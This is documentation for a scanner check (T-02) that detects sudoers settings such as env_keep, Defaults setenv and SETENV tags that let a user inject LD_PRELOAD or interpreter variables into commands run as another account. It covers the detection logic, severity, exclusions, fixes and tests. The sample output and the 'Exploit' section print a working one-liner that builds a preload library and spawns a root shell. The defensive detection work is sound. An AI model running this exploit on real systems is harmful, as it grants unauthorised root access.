# T-02 — LD_PRELOAD allowed through sudoers

ATT&CK: T1574.006. Package: `checks/pkg/sudorules` (entry point `sudorules.CheckPreload` -> `scanPreload` in `analyze.go`; parsing shared with T-01 in `parse.go`).

## What it looks for

Any sudoers configuration that lets the invoker force a code-loading environment
variable into a command they may run as another account, turning that command into
arbitrary code execution as that account. Two families:

1. **Loader variables** `LD_PRELOAD` and `LD_LIBRARY_PATH` (`loaderVars`). These
   subvert *any* dynamically linked program, so they are reported whenever the
   route exists, regardless of the command.
2. **Interpreter variables** that redirect where an interpreter or a
   non-interactive shell loads code from (`envvars.go`): `PYTHONPATH`, `PERL5LIB`,
   `PERLLIB`, `RUBYLIB`, `RUBYOPT`, `NODE_OPTIONS`, `BASH_ENV`. Each matters only
   when the permitted command actually runs the matching interpreter, so a finding
   is emitted **only when that consumer is confirmed** (see "Interpreter
   variables" below). This is the Admirer / Meta / PEN-200 archetype.

**Inputs**: identical to T-01 — `/etc/sudoers` plus the valid files in `/etc/sudoers.d`,
falling back to `sudo -n -l` when none can be read. The same host filter and the same
alias expansion apply, because both checks call the same `Parse`.

**Logic** (`scanPreload`): for every parsed rule that grants at least one command, and
for every user token on that rule, `preloadVector` asks whether that invoker can inject
the loader variable. Three independent routes, checked in order:

1. **`env_keep` preserves `LD_PRELOAD`/`LD_LIBRARY_PATH`** (`preloadKeptForUser`).
   Evidence phrase: `env_keep preserves LD_PRELOAD`. Example command: the first command
   of the rule.
2. **`Defaults setenv`** lets the invoker pass any variable on the sudo command line
   even without `env_keep` (`setenvForUser`). Phrase: `Defaults setenv lets the caller
   pass LD_PRELOAD on the sudo command line`.
3. **A `SETENV:` tag on a command** does the same for that one command. Phrase: `the
   command is tagged SETENV, letting the caller pass LD_PRELOAD`. The example command is
   that tagged command.

The `env_keep` evaluation (`preloadKeptIn`) is operator-aware and order-sensitive:
`+=` adds, `-=` removes (a hardening step, not a finding), and a bare `env_keep = "LIST"`
replaces the whole list, so a loader variable kept by an earlier `+=` but missing from
the replacement is cleared. The last clause for a variable wins.

Scoping (`flagForUser`) is per invoking user, for both `env_keep` and `setenv`:

- An unscoped `Defaults` applies to everyone.
- `Defaults:user`, `Defaults:%group` and `Defaults:ALL` bind to the user running sudo.
  The scope's effective value is the global Defaults text followed by that scope's text,
  evaluated together, so a scoped `-=` can undo a global `+=` and vice versa. Only
  scopes whose result differs from the global value are recorded.
- Resolution order: an exact scope token (user, or the same `%group` spelling), then a
  `%group` scope whose members (via `/etc/group` and primary gids) include the user,
  then `Defaults:ALL`, then the global value.
- `Defaults@host` and `Defaults>runas` are ignored: they do not change which invoking
  user keeps the environment.

`SETENV:`/`NOSETENV:` follow sudoers tag semantics — they carry forward to the commands
after them on the line, a later `NOSETENV:` turns it off, and concatenated tags
(`SETENV:NOPASSWD:`) are peeled one at a time.

### Interpreter variables (`envvars.go`)

`interpVarFindings` runs alongside the loader-variable pass, for the same rules and
actors. For each command a rule grants and each interpreter variable, a variable is
**available** to the invoker when `env_keep` preserves it for that user
(`policy.InterpKept` / `InterpScopes`, resolved by `envKeptForUser` with the same
scope precedence as the loader case), when a global/scoped `Defaults setenv`
applies, or when the command carries a `SETENV:` tag.

An available variable is reported only when the command is a **confirmed consumer**
of its interpreter (`commandInterpreters`):

- the program is the interpreter itself — `python`/`pythonX[.Y]`, `perl`, `ruby`,
  `node`/`nodejs`, or `bash` with a script/`-c` argument (a bare interactive
  `bash` does not read `BASH_ENV`);
- the program is a script with a canonical extension (`.py`/`.pl`/`.rb`/`.js`),
  confirmed or corrected by its shebang when readable;
- the program is a readable shell script whose body invokes the interpreter at a
  command position (comment-stripped) — the child inherits the preserved variable
  (the Admirer wrapper-runs-python case); or a `/bin/bash` script, which reads
  `BASH_ENV`;
- the command is `ALL` (the attacker can run any interpreter).

When the command is an **existing file the scanner cannot read** (so neither
confirmed nor ruled out) and a variable is available, one `LOW` "unconfirmed"
finding is emitted instead. When the command is readable and runs no matching
interpreter, nothing is reported — this is the zero-false-positive guard: e.g.
`env_keep += PYTHONPATH` with a rule for `/usr/bin/find` is **not** a finding.

The exploit command (`interpExploit`) is variable-specific: a planted module for
`PYTHONPATH`/`PERL5LIB`/`RUBYLIB`, `RUBYOPT=-r`/`NODE_OPTIONS=--require` for those,
and a `BASH_ENV` file for a bash script. Version note (VM-verified on sudo 1.8.16
and 1.9.17p2): `env_keep` preserves every interpreter variable across sudo by both
the exported-environment and the command-line route; unlike `LD_PRELOAD` (which the
loader strips from setuid sudo's own environment, leaving only the command-line
route), the interpreter variables survive the simpler `export VAR=…; sudo script`.

Actor and victim resolution is shared with T-01: `victims(rule)` (run-as list, empty
means root, `ALL` means root, `(:group)` gives nothing) and `actors(t, []string{u},
victim)`. One finding per actor and victim pair; `dedupeAndSort` removes duplicates and
sorts by victim then evidence.

**Finding fields**: `Path` is the policy source (`/etc/sudoers`, or `sudo -l`),
`Evidence` is `<actor> may run a command as <victim>, and <why>`, `Effect` is `load a
crafted library into such a command and run code as <victim>`, and `Command` is the
build-and-run one-liner (`preloadHook` plus the sudo invocation). No `Capabilities` are
set, so the finding renders an `abuse:` line.

## Severity

T-02 never sets `Finding.Sev` and attaches no capabilities, so the computed rule for a
finding with an actor and no capabilities applies:

- victim is root -> **CRITICAL**
- victim is any other account -> **HIGH**

## Not reported

- **`!env_reset` on its own.** sudo strips `LD_*` regardless of `env_reset`, so this is
  not a route. It is deliberately absent from `preloadVector`.
- **Rules with no granted commands** (`len(rule.Cmnds) == 0`), e.g. a deny-only line.
- **`env_keep -= LD_PRELOAD`** and a later `env_keep =` that drops it (`preloadKeptIn`).
- **`Defaults !setenv`** and a `NOSETENV:` tag after a `SETENV:` (`defaultsFlagOn`,
  `parseCmndSpec`).
- **Another user's scoped Defaults.** `Defaults:svc env_keep += LD_PRELOAD` does not make
  alice's rule a finding (`flagForUser`).
- **Admin groups, admin users, root/uid-0 users, and self-impersonation** — the same
  `actors` suppressions as T-01. A user in `sudo`/`wheel`/`admin`/`root` already holds
  root, so a kept `LD_PRELOAD` on their rule is not reported, and they are left out of a
  `%group` rule's member list. On the `sudo -n -l` route the parsed user is the account
  running the tool, so an admin running it as themselves sees T-02 clean.
- **Group-only run-as `(:group)`** — `victims` returns nil.
- **Rules scoped to another host** — dropped by `hostApplies` during `Parse`.
- **Ignored drop-ins** — `/etc/sudoers.d` names containing `.` or ending in `~`.
- **An interpreter variable with no confirmed consumer.** `env_keep += PYTHONPATH`
  (etc.) with a rule whose command does not run the matching interpreter — e.g.
  `/usr/bin/find`, `/bin/cat`, a readable script with no interpreter call — produces
  nothing. The variable is harmless unless something consumes it.
- **`HOME` and `XDG_CONFIG_HOME`.** These are consumed only by specific programs that
  execute a configuration file under the directory (e.g. a program that sources an
  init file, or `neofetch` reading `config.conf` under `XDG_CONFIG_HOME` on Meta).
  Confirming that generically needs per-program knowledge, so reporting them would
  risk false positives; they are deliberately omitted (`interpEnvVars`). Review a
  rule that keeps `HOME`/`XDG_CONFIG_HOME` by hand.
- **`PYTHONSTARTUP`** (read only by an *interactive* interpreter) and **`PYTHONHOME`**
  (misdirects the whole standard library rather than cleanly loading one module) are
  likewise omitted.

Note: unlike T-01, T-02 does **not** consider whether the granted command is itself a
break-out, and noexec is irrelevant here (loading a library or module is in-process).

## Expected output

### Positive

Assumed input. `/etc/sudoers`, readable, with `alice` (uid 1001) unprivileged:

```
Defaults env_keep += "LD_PRELOAD"
alice ALL=(root) NOPASSWD: /usr/bin/id
```

Run block:

```

[+] T-02 - LD_PRELOAD allowed through sudoers
[!] /etc/sudoers user alice may run a command as root, and env_keep preserves LD_PRELOAD
      severity: CRITICAL
      effect: load a crafted library into such a command and run code as root
      who:    user alice -> root
      abuse:  remove LD_PRELOAD from env_keep (and any Defaults setenv / SETENV: tag) for this rule, or drop the rule
      exploit:  printf '#include <stdlib.h>\n__attribute__((constructor)) void x(){setuid(0);system("/bin/sh");}' >/tmp/h.c && gcc -shared -fPIC -o /tmp/hook.so /tmp/h.c; sudo LD_PRELOAD=/tmp/hook.so /usr/bin/id
```

Summary line:

```
true   T-02   LD_PRELOAD allowed through sudoers
```

Confirmed findings:

```
Confirmed findings:
  T-02 /etc/sudoers user alice may run a command as root, and env_keep preserves LD_PRELOAD -> load a crafted library into such a command and run code as root
  T-02 severity: CRITICAL
  T-02 who:     user alice -> root
  T-02 abuse:   remove LD_PRELOAD from env_keep (and any Defaults setenv / SETENV: tag) for this rule, or drop the rule
  T-02 exploit:   printf '#include <stdlib.h>\n__attribute__((constructor)) void x(){setuid(0);system("/bin/sh");}' >/tmp/h.c && gcc -shared -fPIC -o /tmp/hook.so /tmp/h.c; sudo LD_PRELOAD=/tmp/hook.so /usr/bin/id
       see docs/T-02-ld-preload-sudoers.md
```

Variants of the same block:

- `Defaults setenv` instead of `env_keep`: the evidence ends `and Defaults setenv lets
  the caller pass LD_PRELOAD on the sudo command line`.
- `alice ALL=(root) SETENV:NOPASSWD: /usr/bin/id`: the evidence ends `and the command is
  tagged SETENV, letting the caller pass LD_PRELOAD`.
- A non-root victim, e.g. `(bob)`: severity `HIGH`, `who: user alice -> bob`, and the
  exploit line uses `sudo -u bob LD_PRELOAD=/tmp/hook.so ...`.

### Clean

Assumed input (no env_keep of a loader variable, no setenv, no SETENV tag):

```
alice ALL=(root) NOPASSWD: /usr/bin/id
```

```

[+] T-02 - LD_PRELOAD allowed through sudoers
```

```
false  T-02   LD_PRELOAD allowed through sudoers
```

### Unavailable

Assumed state: no sudoers file is readable and `sudo -n -l` gives no listing:

```

[+] T-02 - LD_PRELOAD allowed through sudoers
[error] could not complete: /etc/sudoers is not readable and 'sudo -n -l' gave nothing (it needs a password, or sudo is unavailable); run as root, or run 'sudo -l' by hand
```

```
error  T-02   LD_PRELOAD allowed through sudoers
```

## Confirm by hand

The scanner prints this verification as each finding's `confirm:` line: `sudo -n -l` —
run as the named account it lists the commands that account may run, and as whom.


- `sudo -l` and look at the `Matching Defaults entries` block for `env_keep+=LD_PRELOAD`,
  `env_keep+=LD_LIBRARY_PATH` or `setenv`.
- As root, `grep -R 'env_keep\|setenv\|SETENV' /etc/sudoers /etc/sudoers.d/`, and check
  whether a Defaults line is scoped (`Defaults:<user>`) and whether a later line removes
  the variable again.
- Confirm the route end to end with the exploit command below.

## Exploit

Exactly the command the finding prints:

```
printf '#include <stdlib.h>\n__attribute__((constructor)) void x(){setuid(0);system("/bin/sh");}' >/tmp/h.c && gcc -shared -fPIC -o /tmp/hook.so /tmp/h.c; sudo LD_PRELOAD=/tmp/hook.so /usr/bin/id
```

For a non-root run-as target the sudo call becomes `sudo -u <victim> LD_PRELOAD=/tmp/hook.so <cmd>`.

## Fix

- Remove `LD_PRELOAD` and `LD_LIBRARY_PATH` from every `env_keep` list, global and scoped.
- Remove `Defaults setenv` and any `SETENV:` command tags unless a command genuinely
  needs a caller-set variable.
- Keep `env_reset` on (the default).

## Known limits

- **Only the first command is shown** for the `env_keep` and `setenv` routes
  (`rule.Cmnds[0].Spec`), even when the rule grants several. The route applies to all of
  them.
- **The example command may not be runnable as printed.** `firstWord` strips the pinned
  arguments, so a rule such as `/usr/bin/id -u` prints `sudo ... /usr/bin/id`, which
  sudo would refuse.
- **Admin status is assumed from group membership** (`/etc/group` and `/etc/passwd`),
  as in T-01.
- **`sudo -l` fallback has no per-user scoping** — the Defaults block is taken as
  effective for the current user, which is correct, but the host filter is not applied
  on that route.
- **`LD_AUDIT` and other loader variables are not modelled** — only `LD_PRELOAD` and
  `LD_LIBRARY_PATH` (`loaderVars`).
- **Interpreter-consumer detection is static.** A wrapper that runs the interpreter
  only through an indirection the scanner cannot follow (a variable holding the
  interpreter name, a command substitution) is not confirmed; a readable script that
  *does* name the interpreter at a command position is. An unreadable command yields
  a `LOW` unconfirmed finding, never a confirmed one.
- **`BASH_ENV` on `/bin/sh`.** Only a `bash` shebang (or the `bash` program with a
  script) is treated as a `BASH_ENV` consumer; a `/bin/sh` shebang is not assumed to
  be bash (it is dash on Debian/Ubuntu), so a `BASH_ENV` route through `sh` is not
  reported.
- **The example command names a placeholder module** for `PYTHONPATH`/`PERL5LIB`/
  `RUBYLIB` (`<module-the-script-imports>`); the exact name depends on what the
  target script imports.
- **`env_check`, `env_delete` and `secure_path` are ignored**, as is sudo's built-in
  refusal to honour `LD_PRELOAD` for a setuid target in some builds.
- **A `SETENV:` tag is credited to the whole rule**: if any command on the rule carries
  it, a finding is produced for every victim of the rule, and the example command is the
  tagged one.
- **The finding path never names the drop-in file** — it is always `/etc/sudoers`.

## Tests

`checks/pkg/sudorules/sudorules_test.go` (T-02 cases call `scanPreload`):

- `TestSudoListFallbackDetectsPreload`: `env_keep+=LD_PRELOAD` in a `sudo -l` listing is detected.
- `TestPreloadKeptEnablesAnyCommand`: a global `env_keep += LD_PRELOAD` makes alice's rule a finding.
- `TestPreloadNotKeptIsClean`: without the keep there is no finding.
- `TestPreloadOneFindingPerActorVictim`: a rule with two commands yields exactly one `abuse:` line.
- `TestEnvKeepMinusLDPreloadNotKept`: `env_keep -= "LD_PRELOAD"` is not a finding.
- `TestEnvKeepPlusLDPreloadKept`: control for the above — `+=` is reported.
- `TestEnvKeepLaterRemovalWins`: a later `-=` undoes an earlier `+=`.
- `TestEnvKeepAssignClearsEarlierPreload`: a later `env_keep = "FOO BAR"` clears the keep.
- `TestEnvKeepAssignWithPreloadKept`: `env_keep = "LD_PRELOAD FOO"` is reported.
- `TestScopedEnvKeepPreloadNotGlobal`: `Defaults:bob env_keep` does not flag alice.
- `TestScopedEnvKeepPreloadReportsOwnRule`: `Defaults:svc env_keep` does flag svc's own rule.
- `TestScopedEnvKeepMinusOverridesGlobal`: a scoped `-=` suppresses svc while alice stays reported.
- `TestSetenvTagEnablesPreload`: a `SETENV:` tag is a route, named in the evidence, with `LD_PRELOAD=/tmp/hook.so` in the command.
- `TestNosetenvTagOverridesSetenv`: `SETENV:NOSETENV:` is clean.
- `TestGlobalSetenvEnablesPreload`: `Defaults setenv` is a route.
- `TestScopedSetenvReportsOwnRule`: `Defaults:svc setenv` flags svc's rule.
- `TestScopedSetenvDoesNotLeakToOtherUser`: `Defaults:svc setenv` does not flag alice.
- `TestSetenvOffByNegationStaysClean`: `Defaults !setenv` is clean.
- `TestEnvResetOffAloneNotExploitable`: `Defaults !env_reset` alone is clean.
- `TestPreloadSkipsAdminUser`: `env_keep += LD_PRELOAD` with a rule for `alice` (in `sudo`) is clean.

Interpreter-variable tests (`envvars_test.go`, call `scanPreload`):

- `TestInterpPythonpathEnvKeepPythonCommand`: `env_keep += PYTHONPATH` over a python command is reported.
- `TestInterpPythonpathNonPythonCommandNotReported`: the same keep over `find` is not reported (consumer gating).
- `TestInterpPythonpathWrapperScript`: a readable `.sh` wrapper that runs python is reported (Admirer).
- `TestInterpWrapperCommentMentionNotReported`: a python mention in a comment is not a consumer.
- `TestInterpSetenvTagPython`: a `SETENV:` tag plus a python command reports PYTHONPATH.
- `TestInterpBashEnvBashScript` / `TestInterpBashEnvBareBashNotReported`: `BASH_ENV` fires for a bash script, not a bare interactive `bash`.
- `TestInterpPerl5libPerl`, `TestInterpRubyoptRuby`, `TestInterpNodeOptionsNode`: the other interpreters.
- `TestInterpScriptByExtensionShebang`: a python script named by path is confirmed via its shebang.
- `TestInterpScopedEnvKeepOwnUser` / `TestInterpScopedEnvKeepOtherUserNotReported`: `Defaults:svc env_keep` scoping.
- `TestInterpEnvKeepMinusNotReported`: `env_keep -= PYTHONPATH` is clean.
- `TestInterpAdminUserNotReported`: an admin-group user is not reported.

The remaining tests in the file belong to T-01.
